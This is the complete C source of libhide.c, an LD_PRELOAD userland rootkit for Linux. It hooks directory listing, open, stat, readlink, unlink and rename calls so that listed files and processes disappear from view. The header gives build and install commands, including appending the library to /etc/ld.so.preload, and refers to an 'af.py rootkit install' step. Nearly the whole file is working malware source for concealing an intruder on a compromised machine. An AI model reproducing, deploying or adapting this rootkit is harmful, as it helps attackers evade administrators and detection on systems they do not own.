/*
 * libhide.c - LD_PRELOAD userland hider for Linux.
 *
 * Hides selected basenames / path prefixes from directory listings, stat,
 * open, access, readlink and unlink. A hidden basename also hides processes
 * whose /proc/<pid>/comm matches (seen through readdir on /proc).
 *
 * Hide list: /etc/ld.so.hide, one entry per line:
 *   - "name"     -> hides any path whose basename equals name, and any
 *                   process whose comm equals name
 *   - "/path"    -> hides any path starting with that prefix
 *   - "#" lines  -> comments
 *
 * Build:
 *   gcc -shared -fPIC -O2 -Wall -o libhide.so libhide.c -ldl
 *
 * Install (see af.py rootkit install):
 *   cp libhide.so /usr/lib/systemd/libhide.so
 *   printf '%s\n' /usr/lib/systemd/libhide.so >> /etc/ld.so.preload
 *
 * WARNING: this library is loaded into every dynamically linked process,
 * including sshd and systemd. A crash in here bricks the host; always test
 * with LD_PRELOAD=<path> first and keep a static shell around.
 */

#define _GNU_SOURCE
#include <dirent.h>
#include <dlfcn.h>
#include <errno.h>
#include <fcntl.h>
#include <limits.h>
#include <stdarg.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <unistd.h>

#define MAX_HIDE 32
static char hide_list[MAX_HIDE][PATH_MAX];
static int  hide_n = -1;

static void load_hide(void) {
    if (hide_n >= 0) return;
    hide_n = 0;
    int fd = (int)syscall(SYS_openat, AT_FDCWD, "/etc/ld.so.hide", O_RDONLY);
    if (fd < 0) return;
    char buf[4096];
    ssize_t n = syscall(SYS_read, fd, buf, sizeof(buf) - 1);
    syscall(SYS_close, fd);
    if (n <= 0) return;
    buf[n] = 0;
    char *save = NULL;
    for (char *l = strtok_r(buf, "\r\n", &save); l && hide_n < MAX_HIDE;
         l = strtok_r(NULL, "\r\n", &save)) {
        if (!*l || *l == '#') continue;
        snprintf(hide_list[hide_n++], PATH_MAX, "%s", l);
    }
}

__attribute__((constructor)) static void af_init(void) { load_hide(); }

static int hidden_path(const char *path) {
    if (!path) return 0;
    load_hide();
    for (int i = 0; i < hide_n; i++) {
        const char *h = hide_list[i];
        if (h[0] == '/') {
            if (!strncmp(path, h, strlen(h))) return 1;
        } else {
            const char *b = strrchr(path, '/');
            if (!strcmp(b ? b + 1 : path, h)) return 1;
        }
    }
    return 0;
}

static int hidden_comm(const char *comm) {
    load_hide();
    for (int i = 0; i < hide_n; i++)
        if (hide_list[i][0] != '/' && !strcmp(hide_list[i], comm)) return 1;
    return 0;
}

static int proc_entry_hidden(DIR *d, const char *name) {
    if (name[0] < '0' || name[0] > '9') return 0;
    char link[64], dir[PATH_MAX], comm[64];
    snprintf(link, sizeof link, "/proc/self/fd/%d", dirfd(d));
    ssize_t n = syscall(SYS_readlinkat, AT_FDCWD, link, dir, sizeof(dir) - 1);
    if (n <= 0) return 0;
    dir[n] = 0;
    if (strcmp(dir, "/proc") != 0) return 0;
    char cp[128];
    snprintf(cp, sizeof cp, "/proc/%s/comm", name);
    int fd = (int)syscall(SYS_openat, AT_FDCWD, cp, O_RDONLY);
    if (fd < 0) return 0;
    ssize_t k = syscall(SYS_read, fd, comm, sizeof(comm) - 1);
    syscall(SYS_close, fd);
    if (k <= 0) return 0;
    comm[k] = 0;
    char *nl = strchr(comm, '\n');
    if (nl) *nl = 0;
    return hidden_comm(comm);
}

static int is_proc_exe(const char *path) {
    if (strncmp(path, "/proc/", 6)) return 0;
    const char *p = path + 6, *slash = strchr(p, '/');
    if (!slash || strcmp(slash, "/exe")) return 0;
    char pid[32], cp[64], comm[64];
    size_t n = (size_t)(slash - p);
    if (n == 0 || n >= sizeof pid) return 0;
    memcpy(pid, p, n);
    pid[n] = 0;
    snprintf(cp, sizeof cp, "/proc/%s/comm", pid);
    int fd = (int)syscall(SYS_openat, AT_FDCWD, cp, O_RDONLY);
    if (fd < 0) return 0;
    ssize_t k = syscall(SYS_read, fd, comm, sizeof(comm) - 1);
    syscall(SYS_close, fd);
    if (k <= 0) return 0;
    comm[k] = 0;
    char *nl = strchr(comm, '\n');
    if (nl) *nl = 0;
    return hidden_comm(comm);
}

/* syscall-level fallbacks, used when dlsym(RTLD_NEXT, ...) returns NULL */
static int sys_stat(const char *p, struct stat *b) {
    return (int)syscall(SYS_newfstatat, AT_FDCWD, p, b, 0);
}
static int sys_lstat(const char *p, struct stat *b) {
    return (int)syscall(SYS_newfstatat, AT_FDCWD, p, b, AT_SYMLINK_NOFOLLOW);
}

DIR *opendir(const char *name) {
    static DIR *(*real)(const char *);
    if (!real) real = dlsym(RTLD_NEXT, "opendir");
    if (hidden_path(name)) { errno = ENOENT; return NULL; }
    return real(name);
}

struct dirent *readdir(DIR *d) {
    static struct dirent *(*real)(DIR *);
    if (!real) real = dlsym(RTLD_NEXT, "readdir");
    struct dirent *e;
    while ((e = real(d)))
        if (!hidden_path(e->d_name) && !proc_entry_hidden(d, e->d_name)) return e;
    return NULL;
}

struct dirent64 *readdir64(DIR *d) {
    static struct dirent64 *(*real)(DIR *);
    if (!real) real = dlsym(RTLD_NEXT, "readdir64");
    struct dirent64 *e;
    while ((e = real(d))) {
        if (hidden_path(e->d_name)) continue;
        if (proc_entry_hidden(d, e->d_name)) continue;
        return e;
    }
    return NULL;
}

int open(const char *path, int flags, ...) {
    static int (*real)(const char *, int, ...);
    if (!real) real = dlsym(RTLD_NEXT, "open");
    mode_t m = 0;
    if (flags & (O_CREAT | O_TMPFILE)) {
        va_list ap;
        va_start(ap, flags);
        m = va_arg(ap, mode_t);
        va_end(ap);
    }
    if (hidden_path(path)) { errno = ENOENT; return -1; }
    return real(path, flags, m);
}

int open64(const char *path, int flags, ...) {
    static int (*real)(const char *, int, ...);
    if (!real) real = dlsym(RTLD_NEXT, "open64");
    mode_t m = 0;
    if (flags & (O_CREAT | O_TMPFILE)) {
        va_list ap;
        va_start(ap, flags);
        m = va_arg(ap, mode_t);
        va_end(ap);
    }
    if (hidden_path(path)) { errno = ENOENT; return -1; }
    return real(path, flags, m);
}

int openat(int dfd, const char *path, int flags, ...) {
    static int (*real)(int, const char *, int, ...);
    if (!real) real = dlsym(RTLD_NEXT, "openat");
    mode_t m = 0;
    if (flags & (O_CREAT | O_TMPFILE)) {
        va_list ap;
        va_start(ap, flags);
        m = va_arg(ap, mode_t);
        va_end(ap);
    }
    if (hidden_path(path)) { errno = ENOENT; return -1; }
    return real(dfd, path, flags, m);
}

int openat64(int dfd, const char *path, int flags, ...) {
    static int (*real)(int, const char *, int, ...);
    if (!real) real = dlsym(RTLD_NEXT, "openat64");
    mode_t m = 0;
    if (flags & (O_CREAT | O_TMPFILE)) {
        va_list ap;
        va_start(ap, flags);
        m = va_arg(ap, mode_t);
        va_end(ap);
    }
    if (hidden_path(path)) { errno = ENOENT; return -1; }
    return real(dfd, path, flags, m);
}

int stat(const char *path, struct stat *buf) {
    static int (*real)(const char *, struct stat *);
    if (!real) real = dlsym(RTLD_NEXT, "stat");
    if (hidden_path(path)) { errno = ENOENT; return -1; }
    return real ? real(path, buf) : sys_stat(path, buf);
}

int lstat(const char *path, struct stat *buf) {
    static int (*real)(const char *, struct stat *);
    if (!real) real = dlsym(RTLD_NEXT, "lstat");
    if (hidden_path(path)) { errno = ENOENT; return -1; }
    return real ? real(path, buf) : sys_lstat(path, buf);
}

int fstatat(int dfd, const char *path, struct stat *buf, int flags) {
    static int (*real)(int, const char *, struct stat *, int);
    if (!real) real = dlsym(RTLD_NEXT, "fstatat");
    if (hidden_path(path)) { errno = ENOENT; return -1; }
    return real ? real(dfd, path, buf, flags)
                : (int)syscall(SYS_newfstatat, dfd, path, buf, flags);
}

/* glibc >= 2.28 statx; used by coreutils `stat`, `ls -l`, `find`. */
int statx(int dfd, const char *path, int flags, unsigned int mask, struct statx *buf) {
    static int (*real)(int, const char *, int, unsigned int, struct statx *);
    if (!real) real = dlsym(RTLD_NEXT, "statx");
    if (hidden_path(path)) { errno = ENOENT; return -1; }
    if (!real) { errno = ENOSYS; return -1; }
    return real(dfd, path, flags, mask, buf);
}

/*
 * glibc < 2.33 (Ubuntu 20.04) routes stat()/lstat() through __xstat()/
 * __lxstat(). Hook them too; on newer glibc they are never called.
 */
int __xstat(int ver, const char *path, struct stat *buf) {
    static int (*real)(int, const char *, struct stat *);
    if (!real) real = dlsym(RTLD_NEXT, "__xstat");
    if (hidden_path(path)) { errno = ENOENT; return -1; }
    return real ? real(ver, path, buf) : sys_stat(path, buf);
}

int __lxstat(int ver, const char *path, struct stat *buf) {
    static int (*real)(int, const char *, struct stat *);
    if (!real) real = dlsym(RTLD_NEXT, "__lxstat");
    if (hidden_path(path)) { errno = ENOENT; return -1; }
    return real ? real(ver, path, buf) : sys_lstat(path, buf);
}

int __fxstatat(int ver, int dfd, const char *path, struct stat *buf, int flags) {
    static int (*real)(int, int, const char *, struct stat *, int);
    if (!real) real = dlsym(RTLD_NEXT, "__fxstatat");
    if (hidden_path(path)) { errno = ENOENT; return -1; }
    return real ? real(ver, dfd, path, buf, flags)
                : (int)syscall(SYS_newfstatat, dfd, path, buf, flags);
}

int access(const char *path, int mode) {
    static int (*real)(const char *, int);
    if (!real) real = dlsym(RTLD_NEXT, "access");
    if (hidden_path(path)) { errno = ENOENT; return -1; }
    return real(path, mode);
}

int faccessat(int dfd, const char *path, int mode, int flags) {
    static int (*real)(int, const char *, int, int);
    if (!real) real = dlsym(RTLD_NEXT, "faccessat");
    if (hidden_path(path)) { errno = ENOENT; return -1; }
    return real(dfd, path, mode, flags);
}

ssize_t readlink(const char *path, char *buf, size_t len) {
    static ssize_t (*real)(const char *, char *, size_t);
    if (!real) real = dlsym(RTLD_NEXT, "readlink");
    if (hidden_path(path) || is_proc_exe(path)) { errno = ENOENT; return -1; }
    return real(path, buf, len);
}

ssize_t readlinkat(int dfd, const char *path, char *buf, size_t len) {
    static ssize_t (*real)(int, const char *, char *, size_t);
    if (!real) real = dlsym(RTLD_NEXT, "readlinkat");
    if (hidden_path(path) || is_proc_exe(path)) { errno = ENOENT; return -1; }
    return real(dfd, path, buf, len);
}

int unlink(const char *path) {
    static int (*real)(const char *);
    if (!real) real = dlsym(RTLD_NEXT, "unlink");
    if (hidden_path(path)) { errno = ENOENT; return -1; }
    return real(path);
}

int unlinkat(int dfd, const char *path, int flags) {
    static int (*real)(int, const char *, int);
    if (!real) real = dlsym(RTLD_NEXT, "unlinkat");
    if (hidden_path(path)) { errno = ENOENT; return -1; }
    return real(dfd, path, flags);
}

int rename(const char *oldpath, const char *newpath) {
    static int (*real)(const char *, const char *);
    if (!real) real = dlsym(RTLD_NEXT, "rename");
    if (hidden_path(oldpath) || hidden_path(newpath)) { errno = ENOENT; return -1; }
    return real(oldpath, newpath);
}
